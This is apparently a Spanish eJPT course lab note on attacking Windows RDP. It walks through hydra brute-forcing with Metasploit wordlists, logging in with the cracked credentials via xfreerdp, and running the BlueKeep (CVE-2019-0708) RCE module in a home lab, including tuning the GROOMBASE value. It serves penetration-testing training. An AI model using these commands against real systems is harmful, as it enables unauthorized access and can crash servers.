---
title: "RDP"
aliases:
  - "RDP Exploitation"
  - "BlueKeep"
  - "eJPT - RDP"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/windows
  - tipo/lab
lang: es
---

# 🔬 RDP

[eJPT - PTSv2](../../../README.md) / [2. Host & Network Penetration Testing](../../README.md) / [Ataques a Sistemas/Hosts](../../1-system-attack.md) / [Ataques a Windows](../windows-attacks.md) / **RDP**

## Laboratorio 1

> [!example] 🔬 [Windows: Insecure RDP Service](https://attackdefense.com/challengedetails?cid=1957)
> - IP objetivo: `10.4.18.131`
> - Explotación de **RDP**
> - Diccionarios a utilizar:
>   - `/usr/share/metasploit-framework/data/wordlists/common_users.txt`
>   - `/usr/share/metasploit-framework/data/wordlists/unix_passwords.txt`

### Enumeración

```bash
ping 10.4.18.131

nmap -sV 10.4.18.131
```

```bash
PORT      STATE SERVICE        VERSION
135/tcp   open  msrpc          Microsoft Windows RPC
139/tcp   open  netbios-ssn    Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds   Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
3333/tcp  open  ssl/dec-notes?
49152/tcp open  msrpc          Microsoft Windows RPC
49153/tcp open  msrpc          Microsoft Windows RPC
49154/tcp open  msrpc          Microsoft Windows RPC
49155/tcp open  msrpc          Microsoft Windows RPC
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows
```

![](assets/image-20230314205710077.png)

- Usar el módulo [rdp_scanner](https://www.rapid7.com/db/modules/auxiliary/scanner/rdp/rdp_scanner/) de Metasploit para comprobar si el puerto `3333` está ejecutando RDP:

```bash
msfconsole
```

```bash
use auxiliary/scanner/rdp/rdp_scanner
set RHOSTS 10.4.18.131
set RPORT 3333
run
```

![Módulo rdp_scanner de Metasploit](assets/image-20230314210003571.png)

> [!info] 📌 Hallazgo
> El servicio **RDP está expuesto en el puerto objetivo `3333`**, y no en el puerto predeterminado `3389`.

### Fuerza bruta contra RDP (RDP Brute-force)

- Probar `hydra` para encontrar un usuario y contraseña válidos:

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt rdp://10.4.18.131 -s 3333
```

```bash
[3333][rdp] host: 10.4.18.131   login: sysadmin   password: samantha
[3333][rdp] host: 10.4.18.131   login: demo   password: victoria
[3333][rdp] host: 10.4.18.131   login: auditor   password: elizabeth
[3333][rdp] host: 10.4.18.131   login: administrator   password: qwertyuiop
```

![hydra](assets/image-20230314210954773.png)

- `freerdp` no puede utilizarse en este laboratorio.
- Usar **`xfreerdp`** para conectarse al objetivo mediante RDP:

```bash
xfreerdp /u:administrator /p:qwertyuiop /v:10.4.18.131:3333
```

![Conexión RDP establecida con xfreerdp](assets/image-20230314211206593.png)

> [!success]- Revelar Flag 🚩
> `port-number-3333`
>
> ![](assets/image-20230314211258633.png)

------

## Laboratorio 2 - BlueKeep (Extra)

> [!example] 🔬 Home Lab
> He preparado una *Máquina Virtual Windows 2008 R2* vulnerable y la he conectado a la misma red que la máquina virtual de Kali. En el servidor he activado el servicio `RDP` en el puerto predeterminado `3389`.
>
> - Sistema anfitrión/atacante: `Kali Linux`
> - Sistema objetivo: `Windows Server 2008 R2` - IP `192.168.31.131` - `Administrator`:`Eternal17010`
> - Herramienta de explotación:
> - Vulnerabilidad: [CVE-2019-0708 - BlueKeep](https://nvd.nist.gov/vuln/detail/CVE-2019-0708)
> - ❗ **Atacar la memoria del espacio de kernel y sus componentes puede provocar caídas del sistema.**

- *El atacante puede ejecutar código arbitrario de forma remota al obtener acceso a una porción de la memoria del kernel, sin autenticación.*
- Los **PoC** (**P**roof **o**f **C**oncept) y *exploits* de BlueKeep pueden tener naturaleza **maliciosa**; utiliza únicamente código y módulos de explotación verificados.

![Módulos BlueKeep en Metasploit](assets/image-20230314213952365.png)

- RDP activado en el objetivo:

![](assets/image-20230314213648795.png)

### Enumeración

```bash
nmap -sV -sC 192.168.31.131
```

![nmap -sV -sC 192.168.31.131](assets/image-20230314175805319.png)

> [!info] 📌 Hallazgo
> El puerto RDP `3389` está abierto.

### Explotación

```bash
msfconsole
```

```bash
search bluekeep
use 0 # Module auxiliary/scanner/rdp/cve_2019_0708_bluekeep ID
set RHOSTS 192.168.31.131
exploit
```

![Módulo cve_2019_0708_bluekeep de Metasploit](assets/image-20230314214843974.png)

```bash
search bluekeep
use 1 # Module exploit/windows/rdp/cve_2019_0708_bluekeep_rce ID
set RHOSTS 192.168.31.131
show targets
set target 5
exploit
```

![](assets/image-20230314222031244.png)

![Módulo cve_2019_0708_bluekeep_rce de Metasploit](assets/image-20230314220044989.png)

![Caída de Windows Server 2008 R2](assets/image-20230314222843050.png)

> [!warning] Advertencia
> ❗ **Este exploit puede provocar un *Kernel CRASH*, así que ten mucha precaución en entornos de producción.** ❗

#### Ajuste del exploit

- Para hacer funcionar el *exploit*, he seguido las referencias del [blog de Pentest-Tools sobre BlueKeep](https://pentest-tools.com/blog/bluekeep-exploit-metasploit) y el [artículo de Alexandre Vieira](https://alexandrevvo.medium.com/testing-bluekeep-cve-2019-0708-metasploit-module-on-windows-7-ef3f28217b7b).
- En el objetivo WinServer2008, abrir `regedit`:
  - `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp`
  - Establecer la clave de registro `fDisableCam` en `0`.

![](assets/image-20230314222313593.png)

#### Obtención del NPP

- Para que el *exploit* funcione, necesita el valor correcto de `GROOMBASE`, que corresponde a la dirección de inicio del área [Non-Paged Pool](https://docs.microsoft.com/en-us/windows/win32/memory/memory-pools) (NPP).
- La dirección del NPP puede extraerse de un volcado de memoria (*memory dump*) de la máquina objetivo.
- En VMware, tomar un *snapshot* de la máquina virtual objetivo (Win Server 2008 R2):
  - Descargar la herramienta [vmss2core](https://labs.vmware.com/flings/vmss2core;)
  - Desde la carpeta de la VM (*virtual machine*), copiar los archivos `.vmem` y `.vmsn` a la carpeta de la herramienta `vmss2core`
  - Ejecutar la herramienta para generar un archivo `memory.dmp`

```bash
.\vmss2core-sb-8456865.exe -W "WinSrv_2008_R2_x64-Snapshot1.vmsn" "WinSrv_2008_R2_x64-Snapshot1.vmem"
```

- Ejecutar [WinDbg](https://apps.microsoft.com/store/detail/windbg-preview/9PGJGD53TN86?hl=en-us&gl=us) y abrir el archivo `memory.dmp`:
  - Ejecutar `!polfind a` para obtener la salida correspondiente.
  - Esa es la dirección inicial del *Non-Paged Pool*; en este caso, **`fffffa8018c08000`**.

![WinDbg](assets/image-20230314224629902.png)

- Editar el *exploit* y establecer la variable `GROOMBASE` si aún no está definida:
  - En mi caso ya viene configurada con la dirección anterior para el objetivo número `5`: `2008 R2 (6.1.7601 x64 - VMWare 15.1)`.

![](assets/image-20230314225313177.png)

- Guardar el archivo del *exploit* y ejecutar `reload_all` en la interfaz de Metasploit.
- Establecer `GROOMSIZE` en `50`.

```bash
msfconsole
search bluekeep
use 1 # Module exploit/windows/rdp/cve_2019_0708_bluekeep_rce ID
set RHOSTS 192.168.31.131
show targets
set target 5
set GROOMSIZE 50
exploit
```

![RCE de BlueKeep exitoso](assets/image-20230314225747271.png)

------

## Laboratorio 3 (Extra)

> [!example] 🔬 [Windows RDP: Dictionary Attack](https://attackdefense.com/challengedetails?cid=1954)
> - IP objetivo: `10.4.22.41`
> - Explotación de **RDP**
> - Diccionarios a utilizar:
>   - `/usr/share/metasploit-framework/data/wordlists/common_users.txt`
>   - `/usr/share/metasploit-framework/data/wordlists/unix_passwords.txt`

```bash
nmap 10.10.4.22.41

PORT      STATE SERVICE
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
3389/tcp  open  ms-wbt-server
49152/tcp open  unknown
49153/tcp open  unknown
49154/tcp open  unknown
49155/tcp open  unknown
```

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt rdp://10.4.22.41 -s 3389
```

![](assets/image-20230314235059534.png)

```bash
xfreerdp /u:administrator /p:bubbles /v:10.4.22.41
# default port is 3389
```

> [!success]- Revelar Flag 🚩
> `sysadmin-stephaie-123`
>
> ![](assets/image-20230314235250789.png)

------
